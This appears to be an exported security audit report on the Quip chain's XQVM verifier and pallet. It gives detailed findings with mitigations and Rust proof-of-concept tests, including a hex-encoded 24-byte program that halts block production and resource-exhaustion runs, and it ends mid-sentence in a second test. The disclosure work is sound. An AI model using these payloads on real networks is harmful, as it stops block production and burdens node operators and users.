# Grego audit, October 2026: Findings that apply to `xquad`

Source: GregoAI scan exports for wp-1 (qblock proof of useful work and the compute mempool), scanned 2026-11-09, wp-3 (Quip pallets and runtime construction), scanned 2026-11-09. The scan reports in this folder are `repo-wp-1-scan-nov-9-report.pdf`, `repo-wp-3-scan-nov-9-report.pdf`. The scope is the *External Audit Scope for Grego: Quip Chain*, with the frozen commits on `audit-october-2026` in each repository.

This file reproduces the exported findings text for the 6 of 26 findings that apply to `xquad`. The text keeps the wording of the export. Only the headings are shifted down two levels to fit this file. The scan reports are the authoritative copy.

Finding identifiers: W1, W2, and W3 name the scan (wp-1, wp-2, wp-3), and the number is the position of the finding in that scan. Commit messages name the wp-2 findings G-001 to G-003. W2-001 is G-001, W2-002 is G-002, and W2-003 is G-003.

## Applicable findings

| ID | Title | Severity | Why it applies to this repository |
|---|---|---|---|
| [W1-003](#w1-003) | xqvmverifierverify Nonterminates Due To Faulty Register Meet | High | Target is the register merge rule and the solver of the `xqvm` verifier. |
| [W1-008](#w1-008) | Running a chain program does unpriced CPU work and writes permanent data that its fee never covers | Medium | The CPU flavor is in the `xqvm` 0.4.0 interpreter, which builds a label for every jump target before a run. The permanent-data flavor is in `pallet-xqvm` in `quip-validator`. |
| [W1-011](#w1-011) | Instruction Next Lexical Pairing Closes Wrong Frame | Low | Target is the loop pairing of `NEXT` in the `xqvm` data-flow analysis. |
| [W1-013](#w1-013) | Vm exec_energy clones sample before allocation charge | Low | Target is the `ENERGY` instruction of the `xqvm` VM, which clones the sample before the allocation charge. |
| [W1-014](#w1-014) | XQVM verifier counts writes in dead code as real | Low | Target is the block ranges of the two register checks in the `xqvm` verifier. |
| [W3-008](#w3-008) | Underpriced XQVM opcode `GETLINE` makes blocks overrun the slot deadline and drop slots | Medium | Target is the step price of `GETLINE` and `GETQUAD` in `xqvm` metering. |

## Findings that do not apply

- W1-001: store_program Preverifies Unbounded Stack Depth Before Deposit.
- W1-002: pallet xqvm execute Exhausts Shared Wasm Allocator.
- W1-004: Duplicate Rows Satisfy `min_solutions`.
- W1-005: A miner can keep PoW difficulty artifically low by hiding its best answers.
- W1-006: A proposer can keep the solver's solution and lock the reward away forever.
- W1-007: QuantumPow submit_proof Weight Expression Eagerly Decodes Topology.
- W1-009: Miner registry query reads every permanent row before paging, letting anyone stall RPC nodes.
- W1-010: Compute mempool submission weight is benchmarked only on a cache-friendly graph layout.
- W1-012: Zero-Work Answers Take Rewards On Orders Without An Energy Cap.
- W2-001: insert-hybrid-key Leaks the Validator Mnemonic.
- W2-002: Hybrid keys accept an empty sr25519 half, so a signature passes with only its FN-DSA half real.
- W2-003: H4 keys created with a `//` derivation path lose their post-quantum protection.
- W3-001: Anyone can copy another solver's answer and take its compute mempool reward.
- W3-002: A genesis validator can backdate block 1 to 1970 and make a new chain mint 57 years of QUIP at launch.
- W3-003: A small self-nested permissionless call makes a node compute indefinitely, freezing all transaction services.
- W3-004: Unauthenticated Contract Dry-Run Freezes a Node Until Restart.
- W3-005: Block space costs 1 planck per byte, so anyone can fill every block for almost free.
- W3-006: Unpriced 640 KB job orders are stored forever, bloating chain state and freezing mempool settlement.
- W3-007: Restarting the chain from a fresh genesis lets anyone replay every user's old Ethereum transactions.
- W3-009: A miner can submit one proof 8 times to block a better proof and take its qblock reward.

## Detailed findings

<a id="w1-003"></a>

### W1-003: xqvmverifierverify Nonterminates Due To Faulty Register Meet

| Field | Value |
|---|---|
| Severity | High |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `003-xqvmverifierverify-nonterminates-due-to-faulty-register-meet.md` |

**Report heading.** Uploading a 24-byte XQVM program halts block production

#### Summary

Any account can upload a small XQVM program whose verification never finishes. Verification runs while a validator is building a block, so that block is never finished, the upload stays valid in every node's queue, and each following validator gets stuck on it the same way. One transaction, which the attacker is never charged for, stops block production and finality for the whole chain.

#### Description

`store_program` accepts bytecode from any signed account and runs `xqvm::verifier::verify` on it before it holds a deposit or writes storage ([lib.rs#L518-529](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/pallets/xqvm/src/lib.rs#L518-529)). The verifier therefore runs inside the extrinsic, while a validator is building a block.

The verifier first runs a register type analysis ([phase.rs#L165-L170](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/verifier/phase.rs#L165-L170)). A worklist loop re-processes the successors of every block whose state changed, and it has no step limit ([solver.rs#L118-L146](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/solver.rs#L118-L146)). The loop only stops if merging incoming states always moves values in one direction.

The merge rule breaks that ([register.rs#L122-L138](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L122-L138)):

```rust
match (a, b) {
    (T::Any, x) | (x, T::Any) => x,
    (x, y) if x == y => x,
    // ... two rows for related concrete types ...
    (T::Unset, _) | (_, T::Unset) => T::Any,
    _ => T::Conflict,
}
```

`Any` is the starting value that means "no information yet". It is also what `Unset` merged with any concrete type returns. So `Unset` merged with `Int` gives `Any`, but `Unset` merged with `Any` gives `Unset`.

Adding information can therefore move a block's state back up. Inside a loop, the states of the blocks can keep flipping forever.

The 24-byte program `JUMPI1 .1; STOW r0; TARGET; TARGET; TARGET; JUMPI1 .0` does exactly this. Its loop has two entry points, and only one of them writes `r0`. The only gate in front of the verifier counts 6 blocks and loop depth 0, far below the limits of 2,048 and 32.

Filtering one payload does not help. A 32-byte variant passes every other verifier check, and programs of about 530 bytes that write all 256 registers in a loop reach the all-`Any` state that `transfer` treats as dead code ([register.rs#L171-L173](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L171-L173)). The decoder also ignores header bytes 5 and 6 ([program.rs#L201](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/bytecode/program.rs#L201)), so every program has 65,536 encodings with different hashes.

The transaction pool checks the transaction without dispatching the call ([executive/src/lib.rs#L955-L996](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/frame/executive/src/lib.rs#L955-L996)). The upload is accepted, gossiped and never expires. The block builder then runs it synchronously and commits nothing until the call returns ([block-builder/src/lib.rs#L294-L319](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/block-builder/src/lib.rs#L294-L319)).

The call never returns, so the slot worker eventually gives up on the proposal ([slots/src/lib.rs#L207-L222](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/consensus/slots/src/lib.rs#L207-L222)). That window is never longer than 516 seconds: 4 s of each 6 s slot plus a backoff capped at 512 s ([slots/src/lib.rs#L642-L668](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/consensus/slots/src/lib.rs#L642-L668), [service.rs#L320](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/node/src/service.rs#L320)). The block is never sealed, so the fee and nonce changes are thrown away and the same transaction waits for the next author.

Every author that picks it up hangs the same way, so no block is produced and GRANDPA finality stops. Each abandoned attempt also keeps one WebAssembly instance busy for good, and a node allows only 64 ([runtime.rs#L121-L131](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/executor/wasmtime/src/runtime.rs#L121-L131)).

The same signed bytes also work against any node through the `state_call` RPC with `BlockBuilder_apply_extrinsic` ([state/mod.rs#L38-L39](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/rpc-api/src/state/mod.rs#L38-L39)). That route needs no author and never touches the pool. Block import uses the same 64 instances, so 64 such requests stop block import and every other runtime call on that node.

Both runtime crates include the pallet at index 8 ([lib.rs#L1695-1696](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/lib.rs#L1695-1696)). The compute mempool links `xqvm` 0.5.0, whose register and solver code is identical, as it is in 0.5.1.

#### Impact (High)

Any funded account can stop block production and finality for the entire network with one transaction that is never charged. The chain stays halted until validators coordinate a patched node or runtime outside the chain, and the attacker can restart the halt at once with a new encoding of the same program.

#### Mitigation

- Fix the merge rule so that `Unset` merged with a concrete type returns that type ([register.rs#L134](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L134)). The merge then becomes a proper semilattice, so `solve` always terminates, and every program above finishes in milliseconds.

```diff
-        (T::Unset, _) | (_, T::Unset) => T::Any,
+        (T::Unset, x) | (x, T::Unset) => x,
```

- Add a step budget to `solve` ([solver.rs#L118-L146](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/solver.rs#L118-L146)) sized to the weight `store_program` charges, and reject the program with a verifier error when it runs out.
- Ship the fix in both `xqvm` 0.4.0, used by `pallet-xqvm`, and 0.5.0, used by the compute mempool, and replace the unit test that pins the old row ([register.rs#L398-L405](https://github.com/QuipNetwork/xquad/blob/1e40da31628026e4cdd47cfae2c0119450044e6c/xqvm/src/dataflow/register.rs#L398-L405)).
- Until the upgrade is enacted, nodes must keep `Xqvm::store_program` (pallet 8, call 0) out of their pools and blocks, including copies wrapped in `Utility`, `Proxy` or `Multisig` calls ([lib.rs#L1719-1726](https://gitlab.com/quip.network/quip-validator/-/blob/962ea17c389ce6207e117fa21c5a61cb40cd055b/runtime/src/lib.rs#L1719-1726)).
- Public RPC must refuse `state_call` for `BlockBuilder_apply_extrinsic`, because `state_call` runs the runtime stored at whatever block the caller names, including blocks from before the fix ([call\_executor.rs#L108-L115](https://github.com/QuipNetwork/polkadot-sdk/blob/d511a17da276c0958047c84b6d30ae599542edef/substrate/client/service/src/client/call_executor.rs#L108-L115)).

#### Proof of Concept

The test below goes at the end of `runtime/tests/signing_fixture.rs` at commit `962ea17` and runs the compiled runtime through `sc_executor::WasmExecutor`, the executor the node uses. A fresh account holding 0.1 QUIP signs `Xqvm::store_program` with the 24-byte program, and the node's pool check accepts it for gossip with a lifetime that never ends. An honest upload through the same block-building calls finishes in about 60 ms and pays a 0.0013 QUIP fee, while building block 1 with the attack transaction still has not returned after 520 s, longer than the node's 516 s maximum proposal window (86 six-second slots without a block). Afterwards the attacker's balance and nonce are unchanged and the same bytes still validate. Run it with `WASM_BUILD_TOOLCHAIN=1.95.0 cargo test -p quip-protocol-runtime --test signing_fixture test_POC_RegisterMeetVerifierHaltsBlockProduction -- --nocapture`, which takes about nine minutes, most of it the timed wait.

```rust
/// One signed `Xqvm::store_program` from an ordinary account, carrying a
/// 24-byte program, stops block production.
///
/// The test runs the compiled Wasm runtime through `sc_executor::WasmExecutor`,
/// the executor the node uses, and makes the node's own runtime calls: the
/// transaction pool's `TaggedTransactionQueue_validate_transaction`, then the
/// block builder's `Core_initialize_block` and `BlockBuilder_apply_extrinsic`.
#[test]
#[allow(non_snake_case)]
fn test_POC_RegisterMeetVerifierHaltsBlockProduction() {
    use codec::{Decode, Encode};
    use quip_protocol_runtime::{
        native_tx_extension, AccountId, Address, Balance, Header, Runtime, RuntimeCall, Signature,
        SignedPayload, TxExtension, UncheckedExtrinsic, SLOT_DURATION, UNIT, WASM_BINARY,
    };
    use quip_transaction_crypto::{account_id_from_public, HybridPair, HybridTxSignature};
    use sc_executor::WasmExecutor;
    use sp_consensus_babe::{
        digests::{PreDigest, SecondaryPlainPreDigest},
        Slot, BABE_ENGINE_ID,
    };
    use sp_core::{
        traits::{CallContext, CodeExecutor, RuntimeCode, WrappedRuntimeCode},
        Pair as _, H256,
    };
    use sp_io::{SubstrateHostFunctions, TestExternalities};
    use sp_runtime::{
        generic,
        traits::{BlakeTwo256, Hash as _, Header as _},
        transaction_validity::{TransactionSource, TransactionValidity},
        ApplyExtrinsicResult, Digest, DigestItem,
    };
    use std::{
        sync::{mpsc, Arc},
        thread,
        time::{Duration, Instant},
    };

    // The longest the node ever lets one block proposal run: 6 s slots with a
    // 2/3 proposal share (4 s), plus slot lenience capped at 2^7 slots (512 s).
    const MAX_PROPOSAL_WINDOW: Duration = Duration::from_secs(516);

    // One runtime API call, made the way the node makes it.
    fn call(
        executor: &WasmExecutor<SubstrateHostFunctions>,
        state: &mut TestExternalities,
        method: &str,
        data: &[u8],
        context: CallContext,
    ) -> Vec<u8> {
        let wasm = WASM_BINARY.expect("this test needs the Wasm runtime build");
        let fetcher = WrappedRuntimeCode(wasm.into());
        let code = RuntimeCode {
            code_fetcher: &fetcher,
            heap_pages: None,
            hash: sp_core::blake2_256(wasm).to_vec(),
        };
        let (result, native) = executor.call(&mut state.ext(), &code, method, data, context);
        assert!(!native, "{method} must run in Wasm");
        result.unwrap_or_else(|error| panic!("{method} failed: {error}"))
    }

    // Setup: two ordinary accounts with no role. The attacker holds 0.1 QUIP;
    // the honest uploader holds 1 QUIP, enough for the 0.2 QUIP storage deposit.
    const ATTACKER_FUNDS: Balance = UNIT / 10;
    const HONEST_FUNDS: Balance = UNIT;
    let attacker = HybridPair::from_seed_slice(&[0xA7; 32]).expect("valid seed");
    let honest = HybridPair::from_seed_slice(&[0x11; 32]).expect("valid seed");
    let attacker_id = account_id_from_public(&attacker.public());
    let honest_id = account_id_from_public(&honest.public());
    let genesis = RuntimeGenesisConfig {
        balances: pallet_balances::GenesisConfig {
            balances: vec![
                (attacker_id.clone(), ATTACKER_FUNDS),
                (honest_id.clone(), HONEST_FUNDS),
            ],
            ..Default::default()
        },
        ..Default::default()
    }
    .build_storage()
    .expect("genesis builds");

    // Container: magic `XQBC`, version 1, two slot bytes the decoder ignores,
    // code length, CRC-32 of the code, then the code.
    // Attack code: JUMPI1 .1; STOW r0; TARGET; TARGET; TARGET; JUMPI1 .0
    let poison = hex::decode("585142430100000000000934640ace02010b000000000200").unwrap();
    // Control code: HALT
    let benign = hex::decode("5851424301000000000001ff000000ff").unwrap();

    // Sign `Xqvm::store_program` the way a wallet does: immortal era, nonce 0, no tip.
    let sign = |pair: &HybridPair, bytecode: Vec<u8>| -> (UncheckedExtrinsic, H256) {
        TestExternalities::new(genesis.clone()).execute_with(|| {
            let call: RuntimeCall = pallet_xqvm::Call::<Runtime>::store_program {
                bytecode: bytecode.try_into().expect("within MaxProgramSize"),
            }
            .into();
            let tx_extension = native_tx_extension(generic::Era::Immortal, 0, 0);
            let payload =
                SignedPayload::new(call.clone(), tx_extension.clone()).expect("payload builds");
            let signature = payload.using_encoded(|bytes| HybridTxSignature::sign(pair, bytes));
            let signer = Address::Id(account_id_from_public(&pair.public()));
            let extrinsic: UncheckedExtrinsic =
                generic::UncheckedExtrinsic::new_signed(call, signer, signature, tx_extension)
                    .into();
            (extrinsic, frame_system::BlockHash::<Runtime>::get(0))
        })
    };
    let (attack_tx, genesis_hash) = sign(&attacker, poison);
    let (control_tx, _) = sign(&honest, benign.clone());

    // Block 1 as a BABE author starts it: a pre-runtime slot digest, then the
    // timestamp inherent, then transactions from the pool.
    let slot = Slot::from(1u64);
    let pre_digest = PreDigest::SecondaryPlain(SecondaryPlainPreDigest {
        authority_index: 0,
        slot,
    });
    let header = Header::new(
        1,
        H256::zero(),
        H256::zero(),
        genesis_hash,
        Digest {
            logs: vec![DigestItem::PreRuntime(BABE_ENGINE_ID, pre_digest.encode())],
        },
    );
    let timestamp: UncheckedExtrinsic =
        generic::UncheckedExtrinsic::<Address, RuntimeCall, Signature, TxExtension>::new_bare(
            pallet_timestamp::Call::<Runtime>::set {
                now: SLOT_DURATION * u64::from(slot),
            }
            .into(),
        )
        .into();

    let executor = Arc::new(WasmExecutor::<SubstrateHostFunctions>::builder().build());
    let pool_validate = |tx: &UncheckedExtrinsic| -> TransactionValidity {
        let mut parent = TestExternalities::new(genesis.clone());
        let data = (TransactionSource::External, tx, genesis_hash).encode();
        let out = call(
            &executor,
            &mut parent,
            "TaggedTransactionQueue_validate_transaction",
            &data,
            CallContext::Offchain,
        );
        TransactionValidity::decode(&mut &out[..]).expect("decodes")
    };
    let apply = |block: &mut TestExternalities, tx: &UncheckedExtrinsic| -> ApplyExtrinsicResult {
        let out = call(
            &executor,
            block,
            "BlockBuilder_apply_extrinsic",
            &tx.encode(),
            CallContext::Onchain,
        );
        ApplyExtrinsicResult::decode(&mut &out[..]).expect("decodes")
    };
    let account = |state: &mut TestExternalities, who: &AccountId| {
        state.execute_with(|| frame_system::Account::<Runtime>::get(who))
    };

    // Control: an honest upload goes through the same calls at once, pays its
    // fee, has its deposit held and stores the program.
    let mut honest_block = TestExternalities::new(genesis.clone());
    call(
        &executor,
        &mut honest_block,
        "Core_initialize_block",
        &header.encode(),
        CallContext::Onchain,
    );
    assert_eq!(apply(&mut honest_block, &timestamp), Ok(Ok(())));
    let started = Instant::now();
    assert_eq!(apply(&mut honest_block, &control_tx), Ok(Ok(())));
    let control_time = started.elapsed();
    let honest_after = account(&mut honest_block, &honest_id);
    let honest_fee = HONEST_FUNDS - honest_after.data.free - honest_after.data.reserved;
    assert_eq!(honest_after.nonce, 1);
    assert!(honest_fee > 0);
    assert!(honest_block.execute_with(|| {
        pallet_xqvm::Programs::<Runtime>::contains_key(BlakeTwo256::hash(&benign))
    }));
    assert!(control_time < Duration::from_secs(1));

    // 1. Transaction pool: the node admits the attack transaction without
    //    running it, marks it for gossip and keeps it forever (block numbers
    //    are u32, so this longevity never runs out).
    let admitted = pool_validate(&attack_tx).expect("the pool accepts the transaction");
    assert!(admitted.propagate);
    assert!(admitted.longevity > u64::from(u32::MAX));

    // 2. Exploit: the next author builds block 1 with the pooled transaction.
    let (done_tx, done_rx) = mpsc::channel();
    {
        let (executor, genesis, header) = (executor.clone(), genesis.clone(), header.clone());
        let (timestamp, attack_tx) = (timestamp.clone(), attack_tx.clone());
        thread::spawn(move || {
            let mut block = TestExternalities::new(genesis);
            let onchain = CallContext::Onchain;
            call(
                &executor,
                &mut block,
                "Core_initialize_block",
                &header.encode(),
                onchain,
            );
            call(
                &executor,
                &mut block,
                "BlockBuilder_apply_extrinsic",
                &timestamp.encode(),
                onchain,
            );
            let result = call(
                &executor,
                &mut block,
                "BlockBuilder_apply_extrinsic",
                &attack_tx.encode(),
                onchain,
            );
            let _ = done_tx.send(result);
        });
    }
    let started = Instant::now();
    let finished = done_rx.recv_timeout(MAX_PROPOSAL_WINDOW + Duration::from_secs(4));
    let stuck_for = started.elapsed();

    // 3. Impact: block 1 cannot be finished inside the longest window the node
    //    ever allows, so no block is produced and the chain does not advance.
    assert!(finished.is_err(), "block building returned: {finished:?}");
    assert!(stuck_for > MAX_PROPOSAL_WINDOW);

    // The abandoned block never commits, so the next author starts from the
    // same parent: the attacker paid nothing and used no nonce, and the same
    // signed bytes are still valid and still propagated.
    let mut parent = TestExternalities::new(genesis.clone());
    let attacker_after = account(&mut parent, &attacker_id);
    assert_eq!(attacker_after.nonce, 0);
    assert_eq!(attacker_after.data.free, ATTACKER_FUNDS);
    assert_eq!(pool_validate(&attack_tx), Ok(admitted));

    println!(
        "control upload: applied in {control_time:?}, fee {honest_fee} planck\n\
         attack upload: no result after {stuck_for:?} (> {MAX_PROPOSAL_WINDOW:?}), \
         {} six-second slots without a block, attacker paid 0 of {ATTACKER_FUNDS} planck",
        stuck_for.as_secs() / 6
    );
}
```

<a id="w1-008"></a>

### W1-008: Running a chain program does unpriced CPU work and writes permanent data that its fee never covers

| Field | Value |
|---|---|
| Severity | Medium |
| Scan | wp-1 (qblock proof of useful work and the compute mempool), 2026-11-09 |
| Export file | `008-running-a-chain-program-does-unpriced-cpu-work-and-writes-pe.md` |

Running a chain program does unpriced CPU work and writes permanent data that its fee never covers

#### Summary

A chain program can be run in a way that makes every node do far more work, and store far more permanent data, than the run is charged for. One ordinary account can repeat this every block for a small fee, which forces block authors past their time slot and grows archive storage by hundreds of gigabytes per day.

#### Description

The chain lets any account store a small program and run it. Each run is priced by two things: how many bytes the program is, and how many steps it executes ([lib.rs:631-636](quip-validator/pallets/xqvm/src/lib.rs#L631-L636), refunded at [lib.rs:702-707](quip-validator/pallets/xqvm/src/lib.rs#L702-L707)).

```rust
#[pallet::weight(
    T::WeightInfo::execute(T::MaxProgramSize::get())
        .saturating_add(T::WeightPerStep::get().saturating_mul(*step_limit))
)]
```

The price never looks at two things the caller fully controls. One is how many jump targets the program has. The other is how many output slots the caller asks the run to return. Both carry real cost, and both are free.

This has two flavors. They share the same root cause, but they do different damage and need different fixes.

##### Flavor one: unpriced CPU work

Before a run executes a single step, the interpreter builds a text label for every jump target in the program ([vm.rs:711](xqvm-0.4.0/src/vm.rs#L711) calling [stream.rs:179-191](xqvm-0.4.0/src/bytecode/stream.rs#L179-L191)). It then checks that label table on every instruction it reads ([stream.rs:302](xqvm-0.4.0/src/bytecode/stream.rs#L302)).

These labels are never used. Jumps resolve through a separate table, so the label work is pure waste.

None of it is charged. The step counter only starts after the labels are built, and the per-step price was measured on a program with no jump targets, so the per-instruction label check is not in it either.

Inside the on-chain runtime every one of these string allocations is a call out to the host. A program at the maximum of 2,048 basic blocks ([configs/mod.rs:480](quip-validator/runtime/src/configs/mod.rs#L480)) forces thousands of these per run, all free.

Measured on the real runtime, one such run does about 826 microseconds of work but is charged about 79 microseconds. A single looping step over those targets costs about 202 nanoseconds but is charged about 36 nanoseconds.

The gap compounds across a full block. A block filled with these runs is charged 1.5 seconds of work but really takes about 15.7 seconds to build and to import.

A block author has about 4 seconds to build a block before it is thrown away. A block that takes 15 seconds is discarded and the slot is lost.

One missed slot is not a permanent halt, because the next author is granted a longer window. Sustained, it drops the block rate the way a known underpriced opcode does, which is a liveness degradation rather than a stop.

##### Flavor two: unpriced permanent data

On a successful run, the result event copies out every output slot the caller requested, including slots the program never wrote, which are emitted as zeros ([lib.rs:684-700](quip-validator/pallets/xqvm/src/lib.rs#L684-L700)).

```rust
let outputs: BoundedVec<i64, T::MaxOutputSlots> = vm
    .outputs()
    .iter()
    .map(|r| match r {
        RegVal::Int(v) => *v,
        _ => 0i64,
    })
    .collect::<Vec<_>>()
    .try_into()
    .expect("output_slots <= MaxOutputSlots checked above");
```

The caller can ask for the maximum of 256 slots ([configs/mod.rs:496](quip-validator/runtime/src/configs/mod.rs#L496)) on a program that does nothing, and no weight term covers it. Each such run writes about 2 KB of event data for the base run fee.

A full block of these runs writes about 40 MB of events. The event store is kept in the block's final state, so any node that keeps history keeps every block's copy forever.

The chain's own validators run as archive nodes, which keep all of it. At the measured rate that is about 590 GB per day, and a different program shape pushes it higher.

Note that these two flavors are independent. The chain already links a newer interpreter elsewhere that drops the label map, so flavor one is fixed by a version bump. Flavor two lives in the pallet and survives that bump.

The live chain pins the old interpreter, so both flavors are present at the audited commit.

#### Impact (Medium)

An unprivileged account can spend about 21,600 QUIP per day to force block authors past their slot deadline, lowering the block rate for as long as it pays, and to add roughly 590 GB per day of permanent event data that archive validators keep forever.

#### Mitigation

- Bump `pallet-xqvm` to an `xqvm` version at or above `0.4.2`, whose run loop reads instructions without building a label map, which removes the CPU flavor.
- Add an output-slots term to the weight of `execute`, or only emit the slots the program actually wrote, so the event payload is paid for ([lib.rs:684-700](quip-validator/pallets/xqvm/src/lib.rs#L684-L700)).
- As defense in depth, add a per-target weight term to `execute` and charge the label work against the VM budget, so an underpriced interpreter cannot silently reappear.
- Add a runtime integrity test asserting that a full block of refunded `execute` calls wrapped in `Utility::batch` cannot perform more real work than the declared weight accounts for, so the declared-to-actual refund cannot recycle unmetered setup cost again.

#### Proof of Concept

The first runs on the pallet mock and shows the pricing gap directly. The second runs the real runtime compiled to Wasm, through the same executor a node uses, and shows the gap at block scale.

##### PoC 1: the charge ignores both labels and output slots

This test, appended to `quip-validator/pallets/xqvm/src/tests.rs`, runs two equal-length programs (2,047 jump targets versus 2,047 no-ops) and shows the same weight is charged while the target program does thousands of extra heap operations. It then shows that asking for the maximum output slots adds 8 bytes of event per slot at no extra charge. Run it with `cargo test -p pallet-xqvm --lib poc_target_labels -- --nocapture`.

```rust
// ── PoC: TARGET labels and output slots are not priced ───────────────────

/// Counts heap allocations and frees so the PoC can show work that no
/// weight term covers. Inside the Wasm runtime every one of these is a
/// host call (`sp-io` routes `alloc`/`dealloc` to `ext_allocator_*`).
mod poc_alloc {
    use std::alloc::{GlobalAlloc, Layout, System as Sys};
    use std::sync::atomic::{AtomicU64, Ordering};

    pub static ALLOCS: AtomicU64 = AtomicU64::new(0);
    pub static FREES: AtomicU64 = AtomicU64::new(0);

    pub struct Counting;

    unsafe impl GlobalAlloc for Counting {
        unsafe fn alloc(&self, layout: Layout) -> *mut u8 {
            ALLOCS.fetch_add(1, Ordering::Relaxed);
            unsafe { Sys.alloc(layout) }
        }
        unsafe fn dealloc(&self, ptr: *mut u8, layout: Layout) {
            FREES.fetch_add(1, Ordering::Relaxed);
            unsafe { Sys.dealloc(ptr, layout) }
        }
        unsafe fn realloc(&self, ptr: *mut u8, layout: Layout, new: usize) -> *mut u8 {
            // The Wasm runtime has no in-place realloc: it is alloc + copy + free.
            ALLOCS.fetch_add(1, Ordering::Relaxed);
            FREES.fetch_add(1, Ordering::Relaxed);
            unsafe { Sys.realloc(ptr, layout, new) }
        }
    }

    #[global_allocator]
    static COUNTING: Counting = Counting;

    pub fn snapshot() -> (u64, u64) {
        (ALLOCS.load(Ordering::Relaxed), FREES.load(Ordering::Relaxed))
    }
}

#[test]
fn poc_target_labels_and_output_slots_are_unpriced() {
    use codec::Encode;

    new_test_ext().execute_with(|| {
        System::set_block_number(1);

        // Two programs of identical length that both stop on their first
        // step: HALT then 2,047 TARGETs, and HALT then 2,047 NOPs.
        let mut with_targets = vec![HALT];
        with_targets.extend(vec![TARGET; 2_047]);
        let mut with_nops = vec![HALT];
        with_nops.extend(vec![NOP; 2_047]);
        let with_targets = raw_program(with_targets);
        let with_nops = raw_program(with_nops);
        assert_eq!(with_targets.len(), with_nops.len());
        let (h_targets, h_nops) = (program_hash(&with_targets), program_hash(&with_nops));

        // Both are accepted. The TARGET program sits exactly at the block bound.
        assert_eq!(
            ControlFlowShape::of(&with_targets[XQBC_HEADER_LEN..]).blocks,
            MaxProgramBlocks::get()
        );
        assert_ok!(Xqvm::store_program(RuntimeOrigin::signed(1), bounded(with_targets.clone())));
        assert_ok!(Xqvm::store_program(RuntimeOrigin::signed(1), bounded(with_nops)));

        // The run loop builds a label for every TARGET before it charges a step.
        let decoded = Program::decode(&with_targets).unwrap();
        let labels = xqvm::InstructionStream::from_program(&decoded).labels().len();
        assert_eq!(labels, 2_047);

        let run = |hash, slots: u32| {
            let before = poc_alloc::snapshot();
            let post = Xqvm::execute(RuntimeOrigin::signed(2), hash, BoundedVec::default(), slots, 1)
                .expect("program halts on its first step");
            let after = poc_alloc::snapshot();
            (
                post.actual_weight.expect("execute reports actual weight"),
                after.0 - before.0,
                after.1 - before.1,
            )
        };

        // 1. Labels: same charge, thousands of extra heap operations.
        let (w_nops, a_nops, f_nops) = run(h_nops, 0);
        let (w_targets, a_targets, f_targets) = run(h_targets, 0);
        println!("[labels] NOP program:    charged {} ps, {} allocs, {} frees", w_nops.ref_time(), a_nops, f_nops);
        println!("[labels] TARGET program: charged {} ps, {} allocs, {} frees", w_targets.ref_time(), a_targets, f_targets);
        println!(
            "[labels] extra heap operations for the same charge: {}",
            (a_targets + f_targets) - (a_nops + f_nops)
        );
        assert_eq!(w_targets, w_nops, "2,047 labels change nothing in the charge");
        assert!(a_targets >= a_nops + 2 * 2_047, "at least two extra allocations per label");

        // 2. Output slots: same charge, a bigger event of zeros.
        let event_bytes = || {
            System::read_events_no_consensus()
                .map(|record| record.encoded_size())
                .sum::<usize>()
        };
        System::reset_events();
        let (w_0, _, _) = run(h_nops, 0);
        let bytes_0 = event_bytes();
        System::reset_events();
        let (w_max, _, _) = run(h_nops, MaxOutputSlots::get());
        let bytes_max = event_bytes();
        let outputs = match System::read_events_no_consensus().last().map(|r| r.event.clone()) {
            Some(RuntimeEvent::Xqvm(Event::ProgramExecuted { outputs, .. })) => outputs.into_inner(),
            other => panic!("expected ProgramExecuted, got {other:?}"),
        };
        println!(
            "[events] output_slots=0: charged {} ps, event {} bytes; output_slots={}: charged {} ps, event {} bytes",
            w_0.ref_time(),
            bytes_0,
            MaxOutputSlots::get(),
            w_max.ref_time(),
            bytes_max
        );
        assert_eq!(w_max, w_0, "output slots change nothing in the charge");
        assert_eq!(outputs, vec![0i64; MaxOutputSlots::get() as usize], "every unset slot is emitted as 0");
        assert_eq!(bytes_max - bytes_0, 8 * MaxOutputSlots::get() as usize, "8 unpriced bytes per slot");
    });
}
```

##### PoC 2: the gap at block scale on the real runtime

This test, placed at `quip-validator/runtime/tests/xqvm_label_poc.rs`, builds and imports whole blocks through the Wasm executor a node uses. It fills the Normal weight class with single-step runs, each sized exactly as the weight check admits them, for three programs: a no-op control, the target-plus-slots attack, and a labels-only variant.

All three hold the same number of runs and are charged the same 1.5 seconds, but the attack block takes about 15.7 seconds to import and writes about 40 MB of events. It then compares the per-step cost of a loop over 2,047 targets against a loop over one target. Build with Rust 1.95.0 and run with `WASM_BUILD_TOOLCHAIN=1.95.0 cargo test --release -p quip-protocol-runtime --test xqvm_label_poc -- --nocapture`.

```rust
//! PoC: `pallet_xqvm::execute` does work and writes event bytes that its
//! weight never charges.
//!
//! The test runs the compiled Wasm runtime through `sc_executor::WasmExecutor`,
//! the executor the node uses, with the default heap. One ordinary funded
//! account stores four programs, then fills the Normal weight class of a block
